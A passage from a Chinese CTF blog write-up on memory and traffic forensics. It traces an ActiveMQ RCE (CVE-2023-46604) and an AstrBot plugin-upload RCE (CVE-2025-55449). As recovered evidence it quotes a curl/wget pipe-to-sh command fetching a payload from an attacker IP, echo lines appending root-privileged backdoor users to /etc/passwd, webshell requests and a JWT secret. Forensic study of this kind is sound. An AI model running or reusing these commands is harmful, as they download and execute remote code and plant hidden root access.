--add-exports=jdk.xml.dom/org.w3c.dom.html=ALL-UNNAMED --add-exports=jdk.naming.rmi/com.sun.jndi.url.rmi=ALL-UNNAMED -Dactivemq.classpath=/opt/activemq//conf:/opt/activemq//../lib/: -Dactivemq.home=/opt/activemq/ -Dactivemq.base=/opt/activemq/ -Dactivemq.conf=/opt/activemq//conf -Dactivemq.data=/opt/activemq//data -Djolokia.conf=file:/opt/activemq//conf/jolokia-access.xml -jar /opt/activemq//bin/activemq.jar start
```

根据关键词搜索了一番，确定是CVE-2023-46604 ，来自[CVE-2023-46604 ActiveMQ RCE不出网利用-先知社区](https://xz.aliyun.com/news/14973)

### 任务二：找攻击者的IP

**任务2 已完成 任务名称：攻击者的服务器IP 任务分数：150.00 任务类型：静态Flag 注意：flag格式flag{123.123.123.123} **

```bash
┌──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.ip.Addr
Volatility 3 Framework 2.26.2
Progress:  100.00               Stacking attempts finished
NetNS   Index   Interface       MAC     Promiscuous     IP      Prefix  Scope Type      State

4026531840      1       lo      00:00:00:00:00:00       False   127.0.0.1       8       host    UNKNOWN
4026531840      1       lo      00:00:00:00:00:00       False   ::1     128     host    UNKNOWN
4026531840      2       ens18   16:30:72:41:6d:1a       False   154.12.39.86    24      global  UP
4026531840      2       ens18   16:30:72:41:6d:1a       False   fe80::1430:72ff:fe41:6d1a       64      link    UP
┌──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.ip.Link
Volatility 3 Framework 2.26.2
Progress:  100.00               Stacking attempts finished
NS      Interface       MAC     State   MTU     Qdisc   Qlen    Flags

4026531840      lo      00:00:00:00:00:00       UNKNOWN 65536   noqueue 1000    LOOPBACK,LOWER_UP,UP
4026531840      ens18   16:30:72:41:6d:1a       UP      1500    fq      1000    BROADCAST,LOWER_UP,MULTICAST,UP
```

这里的地址不是，真确的。

linux.sockstat.Sockstat

linux.ip.Addr

linux.ip.Link

```bash
026531840      4       39270   39270   7       0x8de0457e5c80  AF_INET STREAM  TCP     154.12.39.86    59884   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39270   8       0x8de0457e3780  AF_INET STREAM  TCP     154.12.39.86    59892   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39332   7       0x8de0457e5c80  AF_INET STREAM  TCP     154.12.39.86    59884   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39332   8       0x8de0457e3780  AF_INET STREAM  TCP     154.12.39.86    59892   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39333   7       0x8de0457e5c80  AF_INET STREAM  TCP     154.12.39.86    59884   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39333   8       0x8de0457e3780  AF_INET STREAM  TCP     154.12.39.86    59892   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39334   7       0x8de0457e5c80  AF_INET STREAM  TCP     154.12.39.86    59884   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   39334   8       0x8de0457e3780  AF_INET STREAM  TCP     154.12.39.86    59892   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   40670   7       0x8de0457e5c80  AF_INET STREAM  TCP     154.12.39.86    59884   199.68.217.92   61231   ESTABLISHED -
4026531840      4       39270   40670   8       0x8de0457e3780  AF_INET STREAM  TCP     154.12.39.86    59892   199.68.217.92   61231   ESTABLISHED -
```

199.68.217.92

### 任务三：攻击者执行的载荷命令

任务3 任务名称：攻击者执行的载荷命令 任务分数：150.00 任务类型：静态Flag flag不包含空格，以flag{}包裹

```bash
──(root㉿kali)-[/home/kali/Desktop/volatility3-2.26.2]
└─# python3 vol.py -f ubtun.lime linux.bash.Bash
Volatility 3 Framework 2.26.2
Progress:  100.00               Stacking attempts finished
PID     Process CommandTime     Command

40782   bash    2025-12-22 16:51:47.000000 UTC  echo "" > ~/.bash_history
40782   bash    2025-12-22 16:51:54.000000 UTC  history -w
41110   bash    2025-12-22 16:56:13.000000 UTC  cd /tmp
41110   bash    2025-12-22 16:57:34.000000 UTC  sudo insmod ./lime-6.8.0-49-generic.ko "path=/tmp/ubuntu_24_04.lime format=lime"
```

bash记录里没有，远程RCE涉及到上传恶意文件，以ip为关键词搜索：

```bash
strings ubtun.lime | grep "199.68.217.92"
```

最后得到：

(curl -fsSL -m180 http://199.68.217.92:61231/slt||wget -T180 -q http://199.68.217.92:61231/slt)|sh

### 任务四：攻击者进行权限维持可疑的服务路径

任务4 任务名称：攻击者进行权限维持可疑的服务路径 任务分数：150.00 任务类型：静态Flag flag格式flag{/tmp/123}

攻击者写入服务文件时，通常涉及 `/etc/systemd/system/` 目录，于是直接strings搜索：

```bash
strings ubtun.lime | grep "/etc/systemd/system/"
```

虽然在 /etc/ 下看到服务文件本身不违法，但 dhclient（DHCP 客户端）是一个核心网络组件。在 Ubuntu/Debian 等现代发行版中，它通常由 NetworkManager 或 systemd-networkd 内部管理，或者是位于 /lib/systemd/system/ 下的 isc-dhcp-client.service。

攻击者在 /etc/systemd/system/ 下创建一个名为 dhclient.service 的文件，是为了利用**优先级机制**（/etc 优先级高于 /lib）来覆盖或伪装成合法的网络服务，从而确保每次开机都能自动运行恶意代码

最后是：

**/etc/systemd/system/dhclient.service**

### 攻击者创建了拥有root权限的账户

任务5 任务名称：攻击者创建了拥有root权限的账户 任务分数：150.00 任务类型：静态Flag flag格式flag{ubuntu}

我尝试了直接搜索/etc/passwd:

```bash
strings ubtun.lime | grep "/etc/passwd"
```

搜所到关键的:

```bash
echo "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
echo "ubunto:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
[201~er_like_root:/root:/bin/bash" >>/etc/passwd
[Ccat /etc/passwd
[200~echo "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
[200~echo "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
cat /etc/passwd
[7mecho "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
[Cecho "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
root@RainYun-eILjeygW:/usr/bin# cat /etc/passwd
root@RainYun-eILjeygW:/usr/bin# cat /etc/passwd
echo "ubunto:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >>/etc/passwd
```

攻击者留下的后门用户有两个：

1. **test**
2. **ubunto**

实则是ubunto,由于这里没有环境验证，经查询WP可知。

## Traffic Analysis

### 问题1：CVE编号是多少

问题1：CVE编号是多少 例：CVE-xxxx-xxxxx

![](./images/02.webp)

[AstrBot 存在上传插件RCE漏洞(CVE-2025-55449) – 漏洞情报订阅](https://rss.biu.life/ti/AstrBot%20%E5%AD%98%E5%9C%A8%E4%B8%8A%E4%BC%A0%E6%8F%92%E4%BB%B6RCE%E6%BC%8F%E6%B4%9E(CVE-2025-55449))

我在使用自动化工具之后，提取到了上传的压缩包，包里面是一个python写的后门程序，于是我过滤http协议流量，找到了上传压缩包得这一条流量，发现了上传的路径事//api/plugin/install-upload，搜索了一下，发现CVE-2025-55449

这些流量很清晰，发现了cmd=pwd的流量，：

```bash
GET //cmd?cmd=pwd HTTP/1.1
Host: 10.0.100.118:6185
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-GB;q=0.8,en;q=0.7

HTTP/1.1 200
content-type: text/html; charset=utf-8
content-length: 9
date: Wed, 10 Dec 2025 08:20:14 GMT
server: hypercorn-h11

/AstrBot
```

pwd会显示当前的路径，回显是/AstrBot

```bash
GET //cmd?cmd=id HTTP/1.1
Host: 10.0.100.118:6185
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Sec-Purpose: prefetch;prerender
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-GB;q=0.8,en;q=0.7

HTTP/1.1 200
content-type: text/html; charset=utf-8
content-length: 39
date: Wed, 10 Dec 2025 08:20:06 GMT
server: hypercorn-h11

uid=0(root) gid=0(root) groups=0(root)
```

这一条流量是id回显的信息说明是root，而且追踪流能发现回显了ls的命令。

在/api/plugin/install-upload结尾的这条流量发现了JWT数据，找JWT就看ey开头

![image-20260119110152786](./images/03.webp)

![image-20260119110252081](./images/04.webp)

伪造用户名是admin

恶意文件名很明显是压缩包里的python文件：

```bash
GET //cmd?cmd=ls HTTP/1.1
Host: 10.0.100.118:6185
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-GB;q=0.8,en;q=0.7

HTTP/1.1 200
content-type: text/html; charset=utf-8
content-length: 146
date: Wed, 10 Dec 2025 08:20:10 GMT
server: hypercorn-h11

CODE_OF_CONDUCT.md
Dockerfile
Dockerfile_with_node
LICENSE
astrbot
compose.yml
data
flag
main.py
packages
pyproject.toml
requirements.txt
uv.lock
```

main.py或者是压缩包的名称？

```bash
GET //cmd?cmd=env HTTP/1.1
Host: 10.0.100.118:6185
Connection: keep-alive
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-GB;q=0.8,en;q=0.7

HTTP/1.1 200
content-type: text/html; charset=utf-8
content-length: 369
date: Wed, 10 Dec 2025 08:20:30 GMT
server: hypercorn-h11

no_proxy=localhost
HOSTNAME=ba3c2155d12e
HOME=/root
GPG_KEY=A035C8C19219BA821ECEA86B64E628F8D684696D
PYTHON_SHA256=8d3ed8ec5c88c1c95f5e558612a725450d2452813ddad5e58fdb1a53b1209b78
https_proxy=
http_proxy=
PATH=/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
LANG=C.UTF-8
PYTHON_VERSION=3.11.14
PWD=/AstrBot
WEBUI_SK=Advanced_System_for_Text

GET /favicon.ico HTTP/1.1
Host: 10.0.100.118:6185
Connection: keep-alive
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36
Accept: image/avif,image/webp,image/apng,image/svg+xml,image/*,*/*;q=0.8
Referer: http://10.0.100.118:6185//cmd?cmd=env
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-GB;q=0.8,en;q=0.7
```

运行路径就是/AstrBot

往下追踪流就能看见cat/flag的流：

flag{80892e26-dbcc-49be-9f40-e14f772741d0}

JWT的key就是Advanced_System_for_Text

[青少年CTF](https://grrchmy.cn/2026/01/19/qing-shao-nian-ctf/)
<https://grrchmy.cn/2026/01/19/qing-shao-nian-ctf/>

作者
:   清屿

发布于
:   2026年1月19日

更新于
:   2026年1月19日

许可协议
:   [CC BY-NC-SA 4.0](https://creativecommons.org/licenses/by-nc-sa/4.0/)

署名-非商业性使用-相同方式共享 4.0 国际

[#青少年CTF](https://grrchmy.cn/tag/%e9%9d%92%e5%b0%91%e5%b9%b4ctf/)
